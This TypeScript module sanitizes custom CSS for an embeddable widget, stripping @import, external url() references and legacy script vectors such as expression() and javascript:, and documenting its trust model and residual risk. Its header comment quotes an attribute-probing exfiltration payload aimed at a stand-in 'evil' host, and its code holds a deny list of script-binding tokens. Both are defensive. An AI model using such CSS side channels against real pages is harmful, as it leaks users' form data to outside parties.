/**
 * Defense-in-depth sanitizer for collaborator-supplied custom CSS (WP-15
 * hardening). Applied server-side in `data.ts` before the payload is served,
 * so the embed loader itself stays tiny and dependency-free.
 *
 * TRUST MODEL — this is NOT a security boundary. Custom CSS is a
 * trusted-collaborator feature: anyone with editor access to a widget can
 * already control its public content, and CSS fundamentally controls the
 * visual rendering of whatever it applies to. Regex-based CSS sanitization
 * cannot be complete (obfuscation via escapes, whitespace, comments,
 * malformed-but-recoverable constructs). What this module does is remove the
 * highest-risk, lowest-legitimate-value constructs:
 *
 *   - `@import` — loads attacker-controlled external stylesheets.
 *   - external/protocol `url(...)` — loads external resources and enables
 *     data-exfiltration side channels (e.g. attribute-value probing via
 *     `input[value^=x] { background: url(//evil/x) }`). Fragment refs (`#x`)
 *     and `data:image/...` URIs are preserved for legitimate theming.
 *   - legacy script-execution vectors: `expression()`, `javascript:`,
 *     `vbscript:`, `-moz-binding`, `behavior:` (dead in modern browsers but
 *     trivial to strip).
 *   - comments (used to obfuscate the tokens above) and over-long input.
 *
 * RESIDUAL RISK (documented, accepted): a malicious editor can still deface
 * or overlay the host page visually (position:fixed overlays, hiding content,
 * restyling host elements). They cannot execute script or load external
 * resources through the constructs above, but visual defacement remains
 * possible by design. Widget owners must treat editor access as delegating
 * control over their site's appearance. A full fix requires sandboxed
 * rendering (iframe) — rejected for Phase 1 as a disproportionate architecture
 * change for a trusted-collaborator feature. See architecture.md.
 */

/** Maximum custom CSS length served to browsers; longer input is truncated. */
export const CUSTOM_CSS_MAX_LENGTH = 8_000;

/**
 * Sanitizes collaborator-supplied custom CSS. Pure and deterministic.
 *
 * @param css - Raw custom CSS from widget config (`null`/empty pass through as `null`).
 * @returns Sanitized CSS, or `null` when there is nothing to serve.
 */
export function sanitizeCustomCss(css: string | null | undefined): string | null {
  if (css === null || css === undefined) return null;
  let out = css.trim();
  if (out.length === 0) return null;

  // Cap length first so the regexes below never run on unbounded input.
  if (out.length > CUSTOM_CSS_MAX_LENGTH) {
    out = out.slice(0, CUSTOM_CSS_MAX_LENGTH);
  }

  // Strip comments — they exist in CSS almost exclusively to obfuscate the
  // token matching below (e.g. `expre/*x*/ssion`) or annotate source, and are
  // never needed at runtime.
  out = out.replace(/\/\*[\s\S]*?\*\//g, '');

  // Strip @import statements entirely (up to their terminating semicolon).
  out = out.replace(/@import\b[^;]*(?:;|$)/gi, '');

  // Neutralize external url(...) references. Keep fragment refs (#id) and
  // data:image/ URIs; replace anything else with `none`. Uses a hand-rolled
  // linear-time scanner rather than a regex: the original expression
  // (/url\(\s*(?:"([^"]*)"|'([^']*)'|([^)"'\s][^)]*?))?\s*\)/gi) backtracks
  // super-linearly on hostile input (SonarQube typescript:S8786), a denial-of-
  // service vector on this security boundary.
  out = neutralizeUrls(out);

  // Neutralize legacy script-binding vectors. Replacements must not contain
  // the original tokens, or the strip would be a no-op.
  out = out.replace(/expression\s*\(/gi, 'void(');
  out = out.replace(/javascript\s*:/gi, 'x-removed:');
  out = out.replace(/vbscript\s*:/gi, 'x-removed:');
  out = out.replace(/-moz-binding/gi, 'x-removed-binding');
  out = out.replace(/behavior\s*:/gi, 'x-removed:');

  const result = out.trim();
  return result.length === 0 ? null : result;
}

/**
 * Returns true for exactly the characters matched by the JavaScript regex
 * `\s` class (whitespace plus line terminators), so the scanner below is
 * behaviorally identical to the regex it replaces.
 */
function isRegexWhitespace(ch: string): boolean {
  return /\s/.test(ch);
}

/** Skips a run of `\s` characters starting at `pos`; returns the new position. */
function skipWhitespace(css: string, pos: number): number {
  let i = pos;
  // charAt (not css[i]) so the indexing is soundly typed under
  // noUncheckedIndexedAccess; it returns '' out of bounds, which is not
  // whitespace, so the loop terminates correctly either way.
  while (i < css.length && isRegexWhitespace(css.charAt(i))) i += 1;
  return i;
}

interface UrlToken {
  /** Index one past the token's closing parenthesis. */
  end: number;
  /** The raw url content exactly as the original regex would capture it. */
  content: string;
}

/**
 * Attempts to match one `url(...)` token starting at `start` (where `css`
 * begins with `url(` case-insensitively), replicating the exact semantics of
 * the original regex `url\(\s*(?:"([^"]*)"|'([^']*)'|([^)"'\s][^)]*?))?\s*\)`:
 *
 *   - double-quoted content ends at the next `"` and may contain `)`;
 *   - single-quoted content ends at the next `'` and may contain `)`;
 *   - bare content starts at the first non-whitespace, non-quote, non-`)`
 *     character and always ends at the first `)` (the lazy quantifier in the
 *     regex only repartitioned trailing whitespace, which `trim()` erases);
 *   - quoted content must be followed only by whitespace then `)` or no
 *     match occurs at this position at all (no fallback can succeed, because
 *     every alternative fails at the quote character);
 *   - `url()` with only whitespace inside matches with empty content.
 *
 * @returns The token extent and content, `'unmatchable'` when no `)` exists
 *   anywhere in the remainder of the string (so no later token can match
 *   either), or `null` when there is no match at this position only.
 */
function scanUrlToken(css: string, start: number): UrlToken | 'unmatchable' | null {
  const pos = skipWhitespace(css, start + 4); // 4 = length of 'url('
  const ch = css[pos];
  if (ch === undefined) return 'unmatchable'; // end of string: no `)` remains

  if (ch === '"' || ch === "'") {
    const close = css.indexOf(ch, pos + 1);
    if (close === -1) return null; // unterminated quote: never matches
    const end = skipWhitespace(css, close + 1);
    if (css[end] !== ')') return null;
    return { end: end + 1, content: css.slice(pos + 1, close) };
  }

  if (ch === ')') {
    // Empty-content form: url() or url(<whitespace>).
    return { end: pos + 1, content: '' };
  }

  // Bare form. `pos` is already past all leading whitespace and `ch` is
  // neither a quote nor `)`, so it always satisfies the regex's first-char
  // class `[^)"'\s]`. The match necessarily ends at the first `)`.
  const close = css.indexOf(')', pos);
  // No `)` in the remainder of the string: without a closing paren no url(
  // token anywhere later can match either, so the caller stops scanning.
  // (This also keeps the scan linear — without it, a long run of `url(`
  // occurrences with no closing paren would rescan the tail once per
  // occurrence, degrading to quadratic time.)
  if (close === -1) return 'unmatchable';
  return { end: close + 1, content: css.slice(pos, close) };
}

/**
 * Replaces every `url(...)` token in `css` with `none`, except fragment refs
 * (`#id`) and `data:image/` URIs, which are preserved verbatim (including
 * their original quoting and whitespace). Linear time in the input length.
 *
 * Matching replicates a global, case-insensitive, left-to-right regex scan:
 * tokens never overlap, scanning resumes after each match, and a position
 * where no token matches is skipped one character at a time — so a `url(`
 * nested inside a malformed or quoted outer token is still found.
 */
function neutralizeUrls(css: string): string {
  const lower = css.toLowerCase();
  let out = '';
  let cursor = 0; // end of the last copied/matched region
  let searchFrom = 0; // where the next `url(` search begins
  for (;;) {
    const start = lower.indexOf('url(', searchFrom);
    if (start === -1) break;
    const token = scanUrlToken(css, start);
    if (token === 'unmatchable') break; // no `)` remains: no token can match
    if (token === null) {
      searchFrom = start + 1;
      continue;
    }
    out += css.slice(cursor, start);
    const raw = token.content.trim().toLowerCase();
    out +=
      raw.startsWith('#') || raw.startsWith('data:image/')
        ? css.slice(start, token.end) // preserved verbatim, like the regex match
        : 'none';
    cursor = token.end;
    searchFrom = token.end;
  }
  out += css.slice(cursor);
  return out;
}
